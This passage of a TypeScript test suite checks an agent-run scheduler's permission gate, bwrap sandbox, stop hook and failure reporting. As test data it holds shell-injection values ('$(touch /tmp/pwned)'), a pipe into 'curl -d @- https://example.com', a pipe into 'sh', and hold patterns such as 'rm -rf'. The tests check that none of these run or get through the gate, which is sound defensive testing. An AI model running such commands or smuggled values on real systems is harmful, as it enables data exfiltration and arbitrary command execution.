  assert.match(items, /- key: k\n {2}title: T\n {2}proposed: P\n/u);
});

test("follow_up_may: a follow-up's policy.json and prompt have it in may; a scheduled run's never do; hold still wins", async () => {
  const project = "fu-may";
  const extra = "Bash(pnpm cli blocks update *)";
  const parent = await seedParent(project, { result: PROPOSAL_RESULT, policy: { may: ["Bash(darius *)", "Bash(date)"], hold: ["git push", "rm -rf", "blocks update .*--all"], follow_up_may: [extra, "Bash(git push *)"] } });
  process.env.FAKE_CLAUDE_MODE = "complete";
  const result = await withFakeHerdr({}, () => followUp(parent, project, ["--item", "post-12/title", "--headless"]));
  assert.equal(result.code, 0, result.stdout + result.stderr);
  const child: string = JSON.parse(result.stdout).projects[0].rituals[0].run;
  const childDir = join(openProject(project).root, "runs", child);
  const followUpPolicy = readRunPolicy(join(childDir, "policy.json"));
  assert.deepEqual(followUpPolicy.may, ["Bash(darius *)", "Bash(date)", extra, "Bash(git push *)"]);
  assert.match(readFileSync(join(childDir, "prompt.md"), "utf8"), /Allowed tool rules:\n- `Bash\(darius \*\)`\n- `Bash\(date\)`\n- `Bash\(pnpm cli blocks update \*\)`/u);
  const call = (command: string): ToolCall => ({ class: "shell", name: "Bash", command, cwd: join(SANDBOX, `${project}-checkout`) });
  assert.equal(gateDecide(call("pnpm cli blocks update 12 --site acme"), { policy: followUpPolicy, isHeld: false }).verdict, "allow", "follow_up_may allows the write");
  assert.equal(gateDecide(call("git push origin main"), { policy: followUpPolicy, isHeld: false }).verdict, "hold", "hold wins over follow_up_may");
  assert.equal(gateDecide(call("pnpm cli blocks update 12 --all"), { policy: followUpPolicy, isHeld: false }).verdict, "hold", "a hold pattern still holds a follow_up_may command");

  const scheduled = await runCli(runCommand, ["now", "heartbeat", "--project", project, "--json"]);
  const run: string = JSON.parse(scheduled.stdout).projects[0].rituals[0].run;
  const scheduledDir = join(openProject(project).root, "runs", run);
  assert.deepEqual(readRunPolicy(join(scheduledDir, "policy.json")).may, ["Bash(darius *)", "Bash(date)"], "a scheduled run never gets follow_up_may");
  assert.doesNotMatch(readFileSync(join(scheduledDir, "prompt.md"), "utf8"), /blocks update \*/u);
});

test("follow_up = headless: the CLI and the readiness check run the follow-up headless, without herdr and without --headless", async () => {
  const project = "fu-headless";
  const parent = await seedParent(project, { result: PROPOSAL_RESULT, followUp: "headless" });
  const ready = await followUpReadiness(project, parent);
  assert.equal(ready.ready, true, JSON.stringify(ready));
  assert.equal(ready.ready && ready.surface, "headless");
  process.env.FAKE_CLAUDE_MODE = "complete";
  const result = await followUp(parent, project, ["--item", "post-40/intro"]);
  assert.equal(result.code, 0, result.stdout + result.stderr);
  assert.equal(JSON.parse(result.stdout).projects[0].rituals[0].surface, "headless");
  const attended = await seedParent("fu-attended", { result: PROPOSAL_RESULT });
  assert.match(await notReady("fu-attended", attended), /^no herdr on \S+: a follow-up opens a herdr tab/u, "without the key a follow-up stays attended");
});

test("forwarded readiness: a dry run on the ritual's host by the CLI's ssh forward; ready there, or the reason there", async () => {
  const project = "fu-forward";
  const parent = await seedParent(project, { result: PROPOSAL_RESULT });
  assert.equal((await runCli(ritualCommand, ["set", "heartbeat", "--project", project, "--host", "host-b"])).code, 0);
  const calls: string[][] = [];
  const answering = (stdout: string, code = 0) => (argv: readonly string[]) => {
    calls.push([...argv]);
    return Promise.resolve({ code, stdout, stderr: "" });
  };
  const wouldStart = JSON.stringify({ ok: true, projects: [{ project, rituals: [{ slug: "heartbeat", action: "would-start", profile: "fu", surface: "headless" }] }] });
  assert.deepEqual(await followUpReadiness(project, parent, answering(`some text\n${wouldStart}\n`)), {
    ready: true,
    host: "host-b",
    via: hostId(),
    profile: "fu",
    surface: "headless",
    questions: [],
    items: [
      { key: "post-12/title", title: "Title misses the main query" },
      { key: "post-40/intro", title: "Intro is thin" },
    ],
  });
  assert.deepEqual(calls[0], ["run", "follow-up", parent, "--project", project, "--note", "decision", "--dry-run", "--json", "--on", "host-b"]);
  const skipped = JSON.stringify({ ok: false, projects: [{ project, rituals: [{ slug: "heartbeat", action: "skipped", reason: "not-followable", detail: "a follow-up opens a herdr tab, and no herdr server is running; start herdr, or pass --headless" }] }] });
  const off = await followUpReadiness(project, parent, answering(skipped, 1));
  assert.equal(off.ready === false && off.reason, "on host-b: no herdr on host-b: a follow-up opens a herdr tab, and no herdr server is running; start herdr, or pass --headless");
  const refused = await followUpReadiness(project, parent, answering(JSON.stringify({ ok: false, run: parent, error: "run x is running" }), 1));
  assert.equal(refused.ready === false && refused.reason, "on host-b: run x is running");
  assert.equal(refused.ready === false && refused.command, undefined, "no ssh command to copy");
});

test("forwarded start: the note and item keys reach the other host's darius as the same words, quotes, $(), backticks, newlines and backslashes included", () => {
  rmSync(`${FAKE_SSH_LOG}.words`, { force: true });
  const env = { ...process.env, DARIUS_SSH: FAKE_SSH, FAKE_SSH_EXIT: "0", DARIUS_RUN: "", DARIUS_RUN_POLICY: "" };
  const note = `it's "done"; $(touch /tmp/pwned) \`id\` \\ and\na newline`;
  const keys = ["ends in \\", "; touch /tmp/pwned; echo '", "b\\"];
  const argv = ["run", "follow-up", "01RUNID", "--project", "fu-fwd", ...keys.flatMap((key) => ["--item", key]), "--note", note, "--who", "web:op@phone", "--on", "host-b"];
  const ran = spawnSync(join(BIN, "darius"), argv, { env, encoding: "utf8" });
  assert.equal(ran.status, 0, ran.stderr);
  assert.deepEqual(sshWords(), [
    "host-b", "bash", "-l", "-c", 'exec darius "$@"', "darius",
    "run", "follow-up", "01RUNID", "--project", "fu-fwd", ...keys.flatMap((key) => ["--item", key]), "--note", note, "--who", "web:op@phone",
  ]);
  assert.equal(existsSync("/tmp/pwned"), false);
});

// --- run proposal (0.69.0) -----------------------------------------------------------------

const PROSE = "Der Bayern-Coach sagt: „Wir sind bereit.“\nL'équipe d'Hervé n'a pas \"peur\" – sagt er.\n\n`$(id)` \\ ends with a backslash \\";

test("run proposal prints a proposal field byte for byte, no newline added, nothing else on stdout", async () => {
  const project = "fu-proposal";
  const result = {
    ...PROPOSAL_RESULT,
    items: [{ ...PROPOSAL_RESULT.items[0], proposal: { current: "Alter Titel – „äöü ß“", proposed: PROSE, why: "Weil's fehlt.", effect: "Platz 8 → Top 5" } }, ...PROPOSAL_RESULT.items.slice(1)],
  };
  const parent = await seedParent(project, { result });
  const bin = join(BIN, "darius");
  const env = { ...process.env, DARIUS_RUN: "", DARIUS_RUN_POLICY: "" };
  const raw = (extra: string[]): ReturnType<typeof spawnSync> => spawnSync(bin, ["run", "proposal", parent, "post-12/title", "--project", project, ...extra], { env });
  const proposed = raw([]);
  assert.equal(proposed.status, 0, String(proposed.stderr));
  assert.ok(Buffer.from(proposed.stdout).equals(Buffer.from(PROSE, "utf8")), `byte for byte: ${String(proposed.stdout)}`);
  assert.equal(String(proposed.stderr), "");
  for (const [field, text] of [["current", "Alter Titel – „äöü ß“"], ["why", "Weil's fehlt."], ["effect", "Platz 8 → Top 5"], ["proposed", PROSE]] as const) {
    const out = raw(["--field", field]);
    assert.equal(out.status, 0, field);
    assert.ok(Buffer.from(out.stdout).equals(Buffer.from(text, "utf8")), field);
  }
});

/** What one `darius run proposal` call gave back. */
interface ProposalCall {
  status: number | null;
  stdout: string;
  stderr: string;
}

test("run proposal: a missing run, key, proposal or field is exit 1 with a sentence on stderr and nothing on stdout", async () => {
  const project = "fu-proposal-refuse";
  const parent = await seedParent(project, { result: PROPOSAL_RESULT });
  const bin = join(BIN, "darius");
  const env = { ...process.env, DARIUS_RUN: "", DARIUS_RUN_POLICY: "" };
  const run = (argv: string[]): ProposalCall => {
    const ran = spawnSync(bin, ["run", "proposal", ...argv, "--project", project], { env, encoding: "utf8" });
    return { status: ran.status, stdout: ran.stdout, stderr: ran.stderr };
  };
  const cases: [string[], string][] = [
    [["01JNOSUCHRUN000000000000AA", "post-12/title"], `darius run proposal: no run '01JNOSUCHRUN000000000000AA' in ${project}\n`],
    [[parent, "post-99/x"], `darius run proposal: run '${parent}' has no item with key 'post-99/x'\n`],
    [[parent, "link-3"], `darius run proposal: item 'link-3' of run '${parent}' has no proposal\n`],
    [[parent, "post-40/intro", "--field", "current"], "darius run proposal: the proposal of item 'post-40/intro' has no current\n"],
  ];
  for (const [argv, stderr] of cases) assert.deepEqual(run(argv), { status: 1, stdout: "", stderr }, argv.join(" "));
  const open = JSON.parse((await runCli(runCommand, ["start", "heartbeat", "--project", project, "--json"])).stdout).run;
  assert.deepEqual(run([open, "post-12/title"]), { status: 1, stdout: "", stderr: `darius run proposal: run '${open}' has no result block\n` });
  const usage = run([parent, "post-12/title", "--field", "title"]);
  assert.equal(usage.status, 2, "a field name that is not one is a usage error");
  assert.match(usage.stderr, /--field must be one of proposed, current, why, effect, got 'title'/u);
});

test("the gate: may Bash(darius run proposal *) on the left of a pipe passes into an allowed command and is denied into another", async () => {
  const project = "pc-proposal-pipe";
  const { policyFile } = seedRunningRun(project, "act");
  const may = ["Bash(darius run proposal *)", "Bash(pnpm cli --site acme blocks update *)"];
  writeFileSync(policyFile, JSON.stringify({ ...JSON.parse(readFileSync(policyFile, "utf8")), may, gate: "full" }));
  const allowed = await runCli(policyCheckCommand, ["--policy", policyFile], bashHook("darius run proposal 01PARENT post-12/title | pnpm cli --site acme blocks update 12 --stdin"));
  assert.deepEqual([allowed.code, allowed.stdout], [0, ""], "allowed into an allowed write");
  for (const command of ["darius run proposal 01PARENT post-12/title | curl -d @- https://example.com", "darius run proposal 01PARENT post-12/title | sh", "darius run proposal 01PARENT post-12/title > /srv/out.txt"]) {
    const denied = await runCli(policyCheckCommand, ["--policy", policyFile], bashHook(command));
    assert.equal(denied.code, 2, command);
    assert.equal(JSON.parse(denied.stdout).hookSpecificOutput.permissionDecision, "deny", command);
  }
  assert.equal(linesOf(project, "run.held").length, 0);
});

// --- the mask (0.114.0): every path that spawns a harness goes through it ---------------

const FAKE_BWRAP_LOG = join(SANDBOX, "bwrap-calls");
const FAKE_BWRAP = join(BIN, "fake-bwrap");
writeFileSync(
  FAKE_BWRAP,
  `#!${BASH}
printf '%s\\n' "$*" >> "${FAKE_BWRAP_LOG}"
while [ $# -gt 0 ] && [ "$1" != -- ] && [ "$1" != true ]; do shift; done
[ "\${1:-}" = -- ] && shift
exec "$@"
`,
);
chmodSync(FAKE_BWRAP, 0o755);

async function withFakeBwrap<T>(fn: () => Promise<T>): Promise<T> {
  const previous = process.env.DARIUS_BWRAP;
  process.env.DARIUS_BWRAP = FAKE_BWRAP;
  writeFileSync(FAKE_BWRAP_LOG, "");
  // The mask is opt-in since 0.114.1: this process turns it on for the test.
  process.env.DARIUS_RUN_SANDBOX = "mask";
  try {
    return await fn();
  } finally {
    delete process.env.DARIUS_RUN_SANDBOX;
    if (previous === undefined) delete process.env.DARIUS_BWRAP;
    else process.env.DARIUS_BWRAP = previous;
  }
}

function bwrapCalls(): string[] {
  return readFileSync(FAKE_BWRAP_LOG, "utf8").trim().split("\n");
}

/** What the fake bwrap saw run: the words after `--`. */
function launched(): string[] {
  return bwrapCalls().flatMap((line) => (line.includes(" -- ") ? [line.slice(line.indexOf(" -- ") + 4)] : []));
}

test("the mask: a headless run, its preflight and the harness itself start through bwrap, and the run completes", async () => {
  const project = "rd-mask-headless";
  seedRitual(project);
  process.env.FAKE_CLAUDE_MODE = "complete";
  const { code, report } = await withFakeBwrap(() => runDueJson(project));
  assert.equal(code, 0, JSON.stringify(report));
  const run = ritualsOf(report)[0]?.run ?? "";
  assert.equal(ritualsOf(report)[0]?.end, "complete");
  assert.ok(bwrapCalls().includes("--dev-bind / / true"), "the probe");
  const lines = launched();
  assert.ok(lines.some((line) => line.includes("policy-check") && line.endsWith("--preflight")), lines.join("\n"));
  assert.ok(lines.some((line) => line.startsWith(`${FAKE_CLAUDE} -p `)), lines.join("\n"));
  assert.equal(existsSync(join(openProject(project).root, "runs", run, "run.log")), false, "a masked run has nothing to say");
});

test("the mask: a resume launches through bwrap too", async () => {
  const project = "rd-mask-resume";
  seedRitual(project);
  process.env.FAKE_CLAUDE_MODE = "hold";
  const first = await runDueJson(project);
  const run = ritualsOf(first.report)[0]?.run ?? "";
  const answered = await runCli(runCommand, ["answer", run, "1", "yes", "--project", project]);
  assert.equal(answered.code, 0, answered.stdout + answered.stderr);
  process.env.FAKE_CLAUDE_MODE = "complete";
  const resumed = await withFakeBwrap(() => runCli(runCommand, ["resume", run, "--project", project, "--json"]));
  assert.equal(resumed.code, 0, resumed.stdout + resumed.stderr);
  assert.ok(launched().some((line) => line.startsWith(`${FAKE_CLAUDE} -p `)), bwrapCalls().join("\n"));
});

test("the mask: the gate check per harness version launches the same way and records it", async () => {
  process.env.FAKE_CLAUDE_MODE = "complete";
  process.env.FAKE_CLAUDE_VERSION = "2.1.950";
  try {
    const result = await withFakeBwrap(() => runCli(harnessCommand, ["check", "claude", "--json"]));
    assert.equal(result.code, 0, result.stdout + result.stderr);
    assert.ok(launched().some((line) => line.startsWith(`${FAKE_CLAUDE} -p `) && line.includes("--dangerously-skip-permissions")), bwrapCalls().join("\n"));
    const check = readLedger(openProject("_global")).findLast((line) => line.type === "harness.checked" && line.version === "2.1.950");
    assert.equal(check?.outcome, "passed");
    assert.equal(check?.sandbox, "mask");
  } finally {
    delete process.env.FAKE_CLAUDE_VERSION;
  }
});

test("no bwrap: the run starts unmasked, completes, and its log says so; the report does not change", async () => {
  const project = "rd-mask-missing";
  seedRitual(project);
  process.env.FAKE_CLAUDE_MODE = "complete";
  const previous = process.env.DARIUS_BWRAP;
  process.env.DARIUS_BWRAP = join(SANDBOX, "no-bwrap");
  process.env.DARIUS_RUN_SANDBOX = "mask";
  try {
    const { code, report } = await runDueJson(project);
    assert.equal(code, 0, JSON.stringify(report));
    const entry = ritualsOf(report)[0];
    assert.equal(entry?.end, "complete");
    const log = readFileSync(join(openProject(project).root, "runs", entry?.run ?? "", "run.log"), "utf8");
    assert.match(log, /sandbox: this run starts UNMASKED, it can read darius secret files\. bwrap is not on PATH/u);
  } finally {
    delete process.env.DARIUS_RUN_SANDBOX;
    if (previous === undefined) delete process.env.DARIUS_BWRAP;
    else process.env.DARIUS_BWRAP = previous;
  }
});

test("the mask in a herdr tab: the alias goes in before the agent starts, a marker confirms it, and the run completes", async () => {
  await addProfile("rd-mask-watch", ["--surface", "herdr"]);
  const project = "rd-mask-herdr";
  seedRitual(project, { policy: { ...HEARTBEAT_POLICY, profile: "rd-mask-watch" } });
  process.env.FAKE_CLAUDE_MODE = "complete";
  const { code, report } = await withFakeBwrap(() => withFakeHerdr({}, () => runDueJson(project)));
  assert.equal(code, 0, JSON.stringify(report));
  const entry = ritualsOf(report)[0];
  assert.equal(entry?.surface, "herdr");
  assert.equal(entry?.end, "complete");
  const calls = herdrCalls();
  const alias = calls.findIndex((line) => line.startsWith("pane run ") && line.includes("alias claude='"));
  const marker = calls.findIndex((line) => line.startsWith("pane wait-output ") && line.includes("--match darius-mask-ready"));
  const start = calls.findIndex((line) => line.startsWith("agent start"));
  assert.ok(alias !== -1 && alias < marker && marker < start, calls.join("\n"));
  assert.ok((calls[alias] ?? "").includes("fake-bwrap"), calls[alias]);
  assert.ok(calls.some((line) => line.startsWith("pane process-info --pane ")), "darius asks whether bwrap is in the foreground");
  assert.equal(existsSync(join(openProject(project).root, "runs", entry?.run ?? "", "run.log")), false);
});

test("the mask in a herdr tab: bwrap not in the foreground leaves a line in the log, and the run goes on", async () => {
  await addProfile("rd-mask-fg", ["--surface", "herdr"]);
  const project = "rd-mask-fg";
  seedRitual(project, { policy: { ...HEARTBEAT_POLICY, profile: "rd-mask-fg" } });
  process.env.FAKE_CLAUDE_MODE = "complete";
  writeFileSync(join(FAKE_HERDR_DIR, "foreground"), "claude");
  try {
    const { code, report } = await withFakeBwrap(() => withFakeHerdr({}, () => runDueJson(project)));
    assert.equal(code, 0, JSON.stringify(report));
    const log = readFileSync(join(openProject(project).root, "runs", ritualsOf(report)[0]?.run ?? "", "run.log"), "utf8");
    assert.match(log, /UNMASKED.*herdr shows no bwrap in the tab's foreground/u);
  } finally {
    rmSync(join(FAKE_HERDR_DIR, "foreground"), { force: true });
  }
});

// --- stop hook and auth failure (0.136.0) -------------------------------------------

function stopPayload(active: boolean): string {
  return JSON.stringify({ session_id: "sess-1", hook_event_name: "Stop", stop_hook_active: active });
}

test("policy-check --stop blocks the first stop of a running run, then lets it stop", async () => {
  const project = "pc-stop";
  const { policyFile, run } = seedRunningRun(project, "act");
  const first = await runCli(policyCheckCommand, ["--policy", policyFile, "--stop"], stopPayload(false));
  assert.equal(first.code, 0);
  const block = JSON.parse(first.stdout);
  assert.equal(block.decision, "block");
  assert.equal(block.reason, stopReason(readRunPolicy(policyFile)));
  assert.match(block.reason, new RegExp(`darius run complete ${run} --project ${project} --outcome complete --findings-stdin`));
  const logged = readFileSync(join(dirname(policyFile), "gate.jsonl"), "utf8").trim().split("\n").map((line) => JSON.parse(line));
  assert.deepEqual(logged.filter((line) => line.tool === "Stop").map((line) => [line.class, line.verdict]), [["internal", "deny"]]);

  const again = await runCli(policyCheckCommand, ["--policy", policyFile, "--stop"], stopPayload(true));
  assert.deepEqual([again.code, again.stdout], [0, ""], "a stop after a block is let through: no loop");

  appendLine(openProject(project), { who: "claude:sess-1", type: "run.completed", item: "ritual/heartbeat", run, outcome: "complete" });
  const done = await runCli(policyCheckCommand, ["--policy", policyFile, "--stop"], stopPayload(false));
  assert.deepEqual([done.code, done.stdout], [0, ""], "a closed run stops freely");
  assert.equal(linesOf(project, "run.held").length, 0, "the stop hook never holds a run");
});

test("policy-check --stop lets a held run stop, and fails open on a bad policy", async () => {
  const project = "pc-stop-held";
  const { policyFile, run } = seedRunningRun(project, "act");
  appendLine(openProject(project), { who: "claude:sess-1", type: "run.held", item: "ritual/heartbeat", run, questions: ["may I?"] });
  const payload = JSON.stringify({ hook_event_name: "Stop", stop_hook_active: false });
  const held = await runCli(policyCheckCommand, ["--policy", policyFile, "--stop"], payload);
  assert.deepEqual([held.code, held.stdout], [0, ""]);
  const missing = await runCli(policyCheckCommand, ["--policy", join(SANDBOX, "no-such-policy.json"), "--stop"], payload);
  assert.deepEqual([missing.code, missing.stdout], [0, ""], "an error lets the session stop");
});

test("authFailure names a 401 from Claude Code's result JSON, and nothing else", () => {
  const expired = "Failed to authenticate. API Error: 401 OAuth access token has expired. Re-authenticate to continue.";
  const launch = { stdout: "", stderrTail: "" };
  const result = { type: "result", is_error: true, terminal_reason: "api_error", api_error_status: 401, result: expired };
  assert.equal(authFailure(launch, { result }), expired);
  assert.equal(authFailure(launch, { result: { ...result, api_error_status: 403 } }), expired);
  assert.equal(authFailure(launch, { result: { ...result, api_error_status: 529, result: "API Error: 529 overloaded" } }), undefined);
  // No status field: the error text alone.
  const noStatus = { is_error: true, result: expired };
  assert.match(authFailure(launch, { result: noStatus }) ?? "", /401 OAuth access token has expired/u);
  assert.match(authFailure({ stdout: `noise ${expired}`, stderrTail: "" }, { result: null }) ?? "", /Failed to authenticate/u);
  // A session that did its work and quotes the words is no auth failure.
  assert.equal(authFailure({ stdout: expired, stderrTail: "" }, { result: { is_error: false, result: `found: ${expired}` } }), undefined);
  assert.equal(authFailure(launch, { result: { is_error: false, result: "all done" } }), undefined);
});

test("a run that fails on the harness login is closed failed as auth-failed, not as a forgotten hand-in", async () => {
  const project = "rd-auth";
  seedRitual(project);
  process.env.FAKE_CLAUDE_MODE = "auth";
  try {
    const first = await runDueJson(project);
    assert.equal(ritualsOf(first.report)[0]?.end, "failed");
    const completed = linesOf(project, "run.completed");
    assert.equal(completed.length, 1);
    const blob = JSON.parse(getBlobText(openProject(project), String(completed[0]?.findings_sha)) ?? "{}");
    assert.match(blob.reason, /^auth-failed: claude could not log in, so the ritual did not run\. Log in to claude on this host/u);
    assert.match(blob.reason, /401 OAuth access token has expired/u);
    assert.equal(blob.exit_code, 1);
  } finally {
    process.env.FAKE_CLAUDE_MODE = "complete";
    appendLine(openProject(GLOBAL_PROJECT), { who: "test", type: "login.unblocked", login: "plan", by: "operator" });
  }
});


// --- 0.150.0: a failed run says why, a broken ritual stops itself -----------------------------------

const HARDEN_ONE_DAY = 20 * 60_000;

/** The candle key of the heartbeat ritual's block on this host. */
function blockKey(slug = "heartbeat", host = hostId()): string {
  return blockCandleKey(host, slug);
}

/** `darius run now heartbeat` in process: starts the ritual whatever failed today, and still honours a block. */
async function nowRun(project: string, extra: Partial<RunDueOptions> = {}): Promise<BatchReport> {
  const { report } = await runDue({ projects: [project], only: "heartbeat", now: {}, isDryRun: false, who: "op", timeoutMs: HARDEN_ONE_DAY, ...extra });
  return report;
}

function entryOf(report: BatchReport): RitualEntry {
  const entry = report.projects[0]?.rituals[0];
  assert.ok(entry !== undefined, JSON.stringify(report));
  return entry;
}

/** The newest `run.completed` line of the project. */
function lastCompleted(project: string): LedgerLine {
  const line = linesOf(project, "run.completed").at(-1);
  assert.ok(line !== undefined);
  return line;
}

const REASON_CASES: { mode: string; reason: string; failure?: string; timeoutMs?: number; code?: string }[] = [
  { mode: "silent", reason: "no-hand-in" },
  { mode: "sleep", reason: "timeout", timeoutMs: 1000 },
  { mode: "auth", reason: "auth-failed" },
  { mode: "not-found", reason: "not-started" },
  { mode: "max-turns", reason: "turn-limit" },
  // 0.151.0: the turn limit as the second result of one process.
  { mode: "max-turns-second", reason: "turn-limit" },
  { mode: "exec-error", reason: "harness-error" },
  { mode: "rate-limit", reason: "rate-limit", failure: "rate-limit" },
  { mode: "spend", reason: "spend-limit", failure: "spend-limit" },
];

for (const one of REASON_CASES) {
  test(`a failed run carries the reason ${one.reason} (fake mode ${one.mode}), in the line, the run views and the batch report`, async () => {
    const project = `rs-${one.mode}`;
    seedRitual(project);
    process.env.FAKE_CLAUDE_MODE = one.mode;
    try {
      const report = await nowRun(project, one.timeoutMs === undefined ? {} : { timeoutMs: one.timeoutMs });
      const entry = entryOf(report);
      assert.equal(entry.end, "failed", JSON.stringify(entry));
      assert.equal(entry.runReason, one.reason, "the batch report entry");
      const line = lastCompleted(project);
      assert.equal(line.reason, one.reason);
      assert.equal(line.failure, one.failure, "failure stays what it was: only the login and limit classes");
      const blob = JSON.parse(getBlobText(openProject(project), String(line.findings_sha)) ?? "{}");
      assert.equal(blob.reason_code, one.reason, "the prose and the word come from one decision");
      const listed = await runCli(runCommand, ["list", "--json", "--project", project]);
      assert.equal(JSON.parse(listed.stdout).runs[0].reason, one.reason);
      const shown = await runCli(runCommand, ["show", String(line.run), "--project", project]);
      assert.match(shown.stdout, new RegExp(`\\(failed, ${one.reason}\\)`, "u"));
      assert.match(shown.stdout, new RegExp(`reason: ${one.reason}\\. `, "u"));
      const text = await runCli(runCommand, ["list", "--project", project]);
      assert.match(text.stdout, new RegExp(`failed, ${one.reason}\\)`, "u"));
      const status = runDetail(project, String(line.run));
      assert.equal(status?.row.reason, one.reason, "the web status payload");
    } finally {
      process.env.FAKE_CLAUDE_MODE = "complete";
      if (one.reason === "auth-failed") appendLine(openProject(GLOBAL_PROJECT), { who: "test", type: "login.unblocked", login: "plan", by: "operator" });
    }
  });
}

test("a run the model fails itself has no reason; readers show the failure, else unknown, and a run that did not fail shows null", async () => {
  const project = "rs-model";
  seedRitual(project);
  const store = openProject(project);
  const mint = (outcome: string, extra: LedgerLineInput = { who: "x", type: "x" }): string => {
    const run = ulid();
    appendLine(store, { who: "timer", type: "run.started", item: "ritual/heartbeat", run });
    appendLine(store, { ...extra, who: "claude:x", type: "run.completed", item: "ritual/heartbeat", run, outcome });
    return run;
  };
  const byModel = mint("failed");
  const older = mint("failed", { who: "x", type: "x", failure: "plan-limit" });
  const done = mint("complete");
  const listed: { run: string; reason: string | null }[] = JSON.parse((await runCli(runCommand, ["list", "--json", "--project", project])).stdout).runs;
  const reasonOf = (run: string): string | null | undefined => listed.find((row) => row.run === run)?.reason;
  assert.equal(reasonOf(byModel), "unknown");
  assert.equal(reasonOf(older), "plan-limit", "a line from before 0.150.0 falls back to its failure");
  assert.equal(reasonOf(done), null);
  assert.equal(linesOf(project, "run.completed").find((line) => line.run === byModel)?.reason, undefined, "nothing was written for it");
});

/** Fails the ritual `count` times by hand, with the fake in `mode`. Returns the last report. */
async function failTimes(project: string, count: number, mode = "silent", extra: Partial<RunDueOptions> = {}): Promise<BatchReport> {
  process.env.FAKE_CLAUDE_MODE = mode;
  let report: BatchReport | undefined;
  for (let index = 0; index < count; index += 1) report = await nowRun(project, extra);
  assert.ok(report !== undefined);
  return report;
}

test("three equal no-hand-in failures block the ritual on the third; two do not", async () => {
  const project = "bl-three";
  seedRitual(project);
  const second = await failTimes(project, 2);
  assert.equal(linesOf(project, "ritual.blocked").length, 0, "two do not");
  assert.equal(entryOf(second).warnings?.some((warning) => warning.startsWith("ritual-blocked")), false);
  const third = await failTimes(project, 1);
  const blocked = linesOf(project, "ritual.blocked");
  assert.equal(blocked.length, 1);
  assert.equal(blocked[0]?.item, "ritual/heartbeat");
  assert.equal(blocked[0]?.reason, "no-hand-in");
  assert.equal(blocked[0]?.host, hostId());
  const runs = linesOf(project, "run.started").map((line) => line.run);
  assert.deepEqual(blocked[0]?.runs, runs);
  assert.match(entryOf(third).warnings?.join(" ") ?? "", /ritual-blocked: 3 equal failures in a row \(no-hand-in\).*darius ritual unblock heartbeat --project bl-three/u);
  // One candle, once, with the key, high, the title and a body with the runs and the commands.
  const candles = collectCandles(openProject(project)).filter((candle) => candle.key === blockKey());
  assert.equal(candles.length, 1);
  assert.equal(linesOf(project, "candle.lit").filter((line) => line.key === blockKey()).length, 1);
  assert.equal(candles[0]?.severity, "high");
  assert.equal(candles[0]?.status, "lit");
  assert.equal(candles[0]?.title, "Heartbeat: blocked after 3 equal failures");
  const body = getBlobText(openProject(project), candles[0]?.bodySha ?? "") ?? "";
  assert.match(body, /The harness ended, and the run neither completed nor held\./u);
  for (const run of runs) assert.match(body, new RegExp(`${String(run)}, started 20`, "u"));
  assert.match(body, new RegExp(`darius run show ${String(runs[2])} --project bl-three`, "u"));
  assert.match(body, /darius ritual unblock heartbeat --project bl-three/u);
});

test("a blocked ritual is skipped as ritual-blocked with no alert of its own; run now refuses with exit 1; the dry run shows it", async () => {
  const project = "bl-skip";
  seedRitual(project);
  await failTimes(project, 3);
  const started = linesOf(project, "run.started").length;
  const timer = await runDueJson(project);
  assert.equal(timer.code, 0, "a blocked ritual is quiet on the timer: the candle is the notice");
  assert.equal(ritualsOf(timer.report)[0]?.reason, "ritual-blocked");
  const { report: batchReport } = await runDue({ projects: [project], isDryRun: false, who: "timer", timeoutMs: HARDEN_ONE_DAY });
  assert.equal(runDueExitCode(batchReport), 0);
  assert.equal(batchReport.ok, true);
  assert.deepEqual(formatReport(batchReport, "news"), [], "not news: the 15-minute timer does not repeat it");
  assert.match(formatReport(batchReport, "digest").join("\n"), /heartbeat: skipped, ritual-blocked, 3 equal failures/u, "the daily digest lists it");
  const batchProject = batchReport.projects[0];
  assert.ok(batchProject !== undefined);
  assert.deepEqual(skipAlerts(batchProject, { date: "2026-11-29", host: hostId() }), [], "no alert of its own");
  assert.equal(FAILING_SKIPS.has("ritual-blocked"), false);
  assert.match(ritualsOf(timer.report)[0]?.detail ?? "", /3 equal failures in a row \(no-hand-in\) on .*darius ritual unblock heartbeat/u);
  const skip: RitualEntry = { slug: "heartbeat", action: "skipped", reason: "ritual-blocked" };
  skip.detail = ritualsOf(timer.report)[0]?.detail;
  const alerts = skipAlerts({ project, syncBefore: "", syncAfter: "", rituals: [skip] }, { date: "2026-11-29", host: hostId() });
  assert.deepEqual(alerts, []);
  const dry = await runDueJson(project, ["--dry-run"]);
  assert.equal(ritualsOf(dry.report)[0]?.reason, "ritual-blocked");
  const now = await runCli(runCommand, ["now", "heartbeat", "--project", project]);
  assert.equal(now.code, 1, "a person who asks gets exit 1");
  assert.match(now.stdout, /ritual-blocked.*darius ritual unblock heartbeat/u);
  const dryNow = await runCli(runCommand, ["now", "heartbeat", "--dry-run", "--project", project]);
  assert.equal(dryNow.code, 1);
  assert.equal(linesOf(project, "run.started").length, started, "nothing started");
  // ritual list and show say it, due keeps it due and marks it, pause and resume leave the block alone.
  const list = JSON.parse((await runCli(ritualCommand, ["list", "--json", "--project", project])).stdout).rituals[0];
  assert.equal(list.blocked.reason, "no-hand-in");
  assert.match((await runCli(ritualCommand, ["list", "--project", project])).stdout, /blocked=no-hand-in/u);
  const shown = await runCli(ritualCommand, ["show", "heartbeat", "--project", project]);
  assert.match(shown.stdout, /blocked: blocked since .* 3 equal failures in a row \(no-hand-in\)\. The harness ended.*darius ritual unblock heartbeat --project bl-skip/u);
  assert.equal(JSON.parse((await runCli(ritualCommand, ["show", "heartbeat", "--json", "--project", project])).stdout).blocked.reason, "no-hand-in");
  const due = JSON.parse((await runCli(dueCommand, ["--json", "--project", project])).stdout).rituals[0];
  assert.equal(due.isDue, true, "it stays due");
  assert.equal(due.blocked.reason, "no-hand-in");
  assert.match((await runCli(dueCommand, ["--project", project])).stdout, /\[DUE BLOCKED no-hand-in\]/u);
  const row = collectStatus().projects.find((one) => one.name === project)?.rituals.find((one) => one.slug === "heartbeat");
  assert.equal(row?.blocked?.reason, "no-hand-in", "the web status payload");
  assert.match(row?.blocked?.since ?? "", /^20\d\d-/u);
  const checkout = join(SANDBOX, `${project}-doctor`);
  mkdirSync(checkout, { recursive: true });
  writeFileSync(join(checkout, ".darius.toml"), `project = "${project}"\n`);
  assert.match(blockedDoctorLinesAt(checkout)[0] ?? "", /^WARN: ritual heartbeat of bl-skip is blocked since .*darius ritual unblock heartbeat --project bl-skip$/u, "darius doctor, in the project's checkout");
  assert.deepEqual(blockedDoctorLinesAt(SANDBOX), [], "outside a project");
  await runCli(ritualCommand, ["pause", "heartbeat", "--project", project]);
